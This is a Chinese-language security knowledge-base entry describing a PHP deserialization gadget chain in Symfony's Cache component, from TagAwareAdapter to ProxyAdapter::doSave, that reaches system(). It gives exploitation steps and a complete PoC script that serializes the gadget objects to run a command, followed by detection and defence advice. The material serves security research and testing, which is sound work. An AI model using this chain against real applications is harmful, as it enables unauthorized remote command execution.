---
id: web-php-deserialization-symfony-cache-tagawareadapter-proxyadapter-dosave-system
title: Symfony Cache 反序列化 POP 链：TagAwareAdapter::__destruct → commit/invalidateTags → pool->saveDeferred → ProxyAdapter::doSave 的 ($this->setInnerItem)($innerItem,$item) 动态调用 → system 执行命令
type: scenario
domain: web
path: web/php/deserialization
technique: symfony-cache-tagawareadapter-proxyadapter-dosave-system
tags:
- php
- symfony
- deserialization
- pop-chain
- cache
- proxyadapter
- tagawareadapter
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
affected_versions: symfony/symfony 影响至 4.4.x-dev（原文标记）
verification:
  verified_by: V1285
  verified_at: '2026-12-15T04:45:45+08:00'
  notes: 已对照原文与 7 张截图核对：TagAwareAdapter::__destruct→commit→invalidateTags→pool->saveDeferred→ProxyAdapter::doSave 的 (array) 强转与 \0*\0poolHash/innerItem 校验、($this->setInnerItem)($innerItem,$item) 动态调用 system 均与截图一致；(array) 强转键名 demo 与 system 手册图吻合；affected_versions 已标注 symfony/symfony 影响至 4.4.x-dev（原文标记）；未复现
url: /docs/web/php/deserialization/web-php-deserialization-symfony-cache-tagawareadapter-proxyadapter-dosave-system/
draft: false
kb_aliases:
- Symfony Cache POP 链
- TagAwareAdapter ProxyAdapter system
- Symfony ProxyAdapter doSave
- CacheItem innerItem poolHash
- symfony/symfony 4.4 反序列化
- (array) 强转 protected 键 \0*\0
---

## 一句话结论

Symfony 组件（原文称影响至 4.4.x-dev 版本）的 Cache 组件存在反序列化 POP 链：`Symfony\Component\Cache\Adapter\TagAwareAdapter::__destruct()` → `commit()` → `invalidateTags([])` 遍历 `$this->deferred` 调 `$this->pool->saveDeferred($item)`；把 pool 设为 `ProxyAdapter`、deferred 设为 `CacheItem`，进入 `ProxyAdapter::doSave()` 后执行 `($this->setInnerItem)($innerItem, $item)` 动态调用——setInnerItem 设为 `'system'`、innerItem 设为命令，即 `system('whoami', $item)` 执行命令。

## 原理

- 入口 `TagAwareAdapter::__destruct()` → `$this->commit()` → `$this->invalidateTags([])`。
- `invalidateTags(array $tags)` 中 `if ($this->deferred) { $items = $this->deferred; foreach ($items as $key => $item) { if ($this->pool->saveDeferred($item)) { unset(...); $ok = false; } } }` → 可对任意 pool 对象调 `saveDeferred($item)`。
- `ProxyAdapter::saveDeferred(CacheItemInterface $item)` → `return $this->doSave($item, __FUNCTION__);`。
- `ProxyAdapter::doSave(CacheItemInterface $item, $method)`：`if (!$item instanceof CacheItem) return false;` → `$item = (array) $item;` 强转数组 → 用 `$item["\0*\0poolHash"]`、`$item["\0*\0innerItem"]` 取值（protected 属性强转后的键名为 `\0*\0name`；private 为 `\0Class\0name`，public 为 `name`，见 (array) 强转 demo 图 06）→ `if ($item["\0*\0poolHash"] === $this->poolHash && $item["\0*\0innerItem"]) { $innerItem = $item["\0*\0innerItem"]; }` → `($this->setInnerItem)($innerItem, $item);`。
- `$this->setInnerItem` 是 ProxyAdapter 的 private 属性，反序列化可控 → 设为 `'system'`；`$innerItem` 取 CacheItem 的 protected `innerItem`（设为 `"whoami"`）。`system` 最多接受两个参数，第一个是命令字符串，第二个（$item 数组）被忽略/作返回值引用 → 命令执行（图 07 PHP 手册 system 说明）。
- 前置：poolHash 匹配——CacheItem 的 protected `poolHash` 与 ProxyAdapter 的 private `poolHash` 设为同值（案例均 1）。
- 为什么成立：(array) 强转让 protected/private 属性以 `\0*\0name` / `\0Class\0name` 键进入数组，随后数组值被当作动态回调参数；私有回调属性 + 可控 innerItem 构成 call_user_func 型 sink。
- 环境：默认 laravel 5.8 未包含 symfony/symfony；需在 composer.json 的 require 加 `"symfony/symfony": "4.*"` 并 composer update（原文复现）。

## 触发条件

- 应用引入 symfony/symfony 4.x（原文称影响至 4.4.x-dev）的 Cache 组件，且存在可控 `unserialize()` 入口。
- TagAwareAdapter、ProxyAdapter、CacheItem 可加载。
- PHP 反序列化默认允许还原 protected/private 属性（serialize 文本里为 `\0*\0` / `\0Class\0` 字节）。

## 利用步骤

1. 构造 `Symfony\Component\Cache\CacheItem`：protected expiry=1、poolHash=1、innerItem="whoami"（命令）。
2. 构造 `Symfony\Component\Cache\Adapter\ProxyAdapter`：private poolHash=1（与 CacheItem 一致）、private setInnerItem='system'。
3. 构造 `TagAwareAdapter`：private deferred=[CacheItem]、private pool=ProxyAdapter。
4. `urlencode(serialize($tagawareadapter))`，提交到 unserialize 入口。
5. 析构 → commit → invalidateTags → saveDeferred → doSave → (setInnerItem)(innerItem, $item) → `system("whoami", ...)`。
6. 有无回显取决于 symfony 版本/上下文（原文称有的版本有回显有的没有）。

## PoC

```php
<?php
namespace Symfony\Component\Cache{
    final class CacheItem
    {
        protected $expiry;
        protected $poolHash;
        protected $innerItem;
        public function __construct($expiry, $poolHash, $command)
        { $this->expiry = $expiry; $this->poolHash = $poolHash; $this->innerItem = $command; }
    }
}
namespace Symfony\Component\Cache\Adapter{
    class ProxyAdapter
    {
        private $poolHash;
        private $setInnerItem;
        public function __construct($poolHash, $func)
        { $this->poolHash = $poolHash; $this->setInnerItem = $func; }
    }
    class TagAwareAdapter
    {
        private $deferred = [];
        private $pool;
        public function __construct($deferred, $pool)
        { $this->deferred = $deferred; $this->pool = $pool; }
    }
}
namespace {
    $cacheitem = new Symfony\Component\Cache\CacheItem(1,1,"whoami");
    $proxyadapter = new Symfony\Component\Cache\Adapter\ProxyAdapter(1,'system');
    $tagawareadapter = new Symfony\Component\Cache\Adapter\TagAwareAdapter(array($cacheitem),$proxyadapter);
    echo urlencode(serialize($tagawareadapter));
}
?>
```

`(array)` 强转键名对照：

```php
class Foo { private $var1 = 1; protected $var2 = 2; public $var3 = 3; }
foreach ((array) new Foo() as $key => $value) {
    echo "key: " . urldecode($key) . " value: " . $value;
}
// key: %00Foo%00var1 / key: %00*%00var2 / key: var3
```

说明：PoC 未在本机执行，仅用于授权测试。

## 变体与关联

- 关联：[[web-php-deserialization-doctrine-rce1-cacheadapter-filewrite-phparrayadapter-include]]（Doctrine CacheAdapter→PhpArrayAdapter 文件写/inclue 链，同用 (array) 强转属性键名）。
- 变体：setInnerItem 可设为其他可调函数（call_user_func 型）；innerItem 换命令；不同 symfony 版本类属性名/结构可能微调（poolHash 需与 innerItem 同对象匹配）。
- 边界：symfony 后续版本修补；无任意 unserialize 入口不可用；生产未引入该组件不可用。

## 检测与防御

- 防御：避免用户可控 `unserialize`（改 JSON）；必须时用 `allowed_classes` 白名单；升级 symfony 至修复版本；移除不必要组件。
- 检测：反序列化数据含 `TagAwareAdapter`/`ProxyAdapter`/`CacheItem` 类名或 `\0*\0` 键；异常 system/proc_open 调用。
- 加固：PHP 配置只允许安全类反序列化；监控 eval/系统函数调用日志。
